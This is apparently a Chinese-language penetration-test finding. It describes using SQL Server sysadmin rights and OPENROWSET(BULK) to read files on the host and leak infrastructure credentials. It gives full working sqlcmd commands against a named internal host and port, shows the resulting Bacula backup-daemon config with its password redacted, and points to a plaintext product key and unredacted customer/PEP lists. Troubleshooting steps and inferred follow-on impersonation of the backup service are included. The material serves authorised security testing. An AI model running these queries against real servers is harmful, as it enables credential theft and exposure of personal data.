# MSSQL sysadmin → OPENROWSET(BULK) 宿主文件读取 → 基础设施凭据泄露

## 结论
只要拿到 SQL Server 的 sysadmin（或 ADMINISTER BULK OPERATIONS），**不需要 xp_cmdshell、不需要任何写操作**，一条只读
`OPENROWSET(BULK ...)` 就能以 SQL Server 服务账户的身份读宿主文件。服务账户默认对 `C:\` 有读权，因此各类明文配置
（备份代理口令、连接串、产品密钥、导出名单）会原样回显。

## 前置条件
1. 可路由到 TDS 端口（命名实例形如 `host,port`）。
2. SQL 登录具备 `sysadmin=1` 或 `HAS_PERMS_BY_NAME(NULL,NULL,'ADMINISTER BULK OPERATIONS')=1`。
3. SQL Server 服务账户对目标文件有读权（默认即满足）。

## 步骤

### 0) 判权（必做，避免把权限错误误判成路径错误）
```sql
SELECT SUSER_SNAME(),
       IS_SRVROLEMEMBER('sysadmin'),
       HAS_PERMS_BY_NAME(NULL,NULL,'ADMINISTER BULK OPERATIONS');
```
实测回显（脱敏后）：`validato | BMV-SERVIDOR39\SB_PROD | 1 | 1`

对应命令行：
```bash
sqlcmd -S 192.168.199.104,50087 -U validato -P '<REDACTED>' -l 10 -y 0 \
  -Q "SELECT SUSER_SNAME(),IS_SRVROLEMEMBER('sysadmin'),HAS_PERMS_BY_NAME(NULL,NULL,'ADMINISTER BULK OPERATIONS')"
```

### 1) 单条只读 SELECT 读文件
```sql
SELECT BulkColumn
FROM OPENROWSET(BULK 'C:\bmv-servidor39-fd.conf', SINGLE_CLOB) AS t;
```
```bash
sqlcmd -S 192.168.199.104,50087 -U validato -P '<REDACTED>' -l 10 -y 0 \
  -Q "SELECT BulkColumn FROM OPENROWSET(BULK 'C:\bmv-servidor39-fd.conf', SINGLE_CLOB) AS t"
```

### 2) 实际回显（原文节选，口令已脱敏）
```
# Client (File Services) to backup
Client {
  Name = bmv-servidor39-fd
  Address = Bmv-Servidor39.correo.int
  FDPort = 9102
  Catalog = MyCatalog
  Password = "<REDACTED>"      # password for FileDaemon
  ...
}
```

### 3) 同一通道旁的旁证（说明"能读一个就能读一片"）
- `C:\temp\clave_sql_server_2019.txt` → SQL Server 2019 产品密钥明文
  `SELECT BulkColumn FROM OPENROWSET(BULK 'C:\temp\clave_sql_server_2019.txt', SINGLE_CLOB) AS t` → `<REDACTED>`
- `F:\pasaje\*.csv` → UIF sujeto obligado / PEP 名单（含 DNI / CUIT / 姓名），同样 BULK 可读。

## 判据
- 判权查询三项均为 1。
- `SELECT BulkColumn ...` 返回**文件正文**（不是报错、不是 NULL），且内容与文件类型自洽（配置块 / CSV 表头）。
- 对照：对不存在的路径应返回 "Cannot bulk load because the file ... could not be opened"；拿到这种错误说明权限可能没问题，是路径写错。

## 影响
- 备份基础设施凭据（Bacula FileDaemon Password）可读 → 据凭据语义可冒充 Director 连 9102 操作该主机备份/还原、
  读取该主机文件系统数据。**本条只验证到"凭据明文可读"，未向 9102 发包**，该利用面属推断。
- 同目录面暴露产品密钥与未脱敏客户/PEP 名单。

## 失败排查
| 现象 | 原因 |
|---|---|
| Cannot bulk load because the file ... could not be opened | 路径非绝对 / 文件被占用 / 服务账户无读权 |
| 无权限错误 | 登录不是 sysadmin 且无 BULK 权限 |
| 结果为空或被截断 | 用 SINGLE_BLOB，或 `-y 0`、`-W` 关截断 |
| 连不上 | 命名实例必须写 `host,port`，且 TDS 端口可达 |

## 纪律
- 全程只读（SELECT / OPENROWSET），不 UPDATE、不写文件、不开 xp_cmdshell。
- 读到的口令/密钥在报告与截图中必须打码。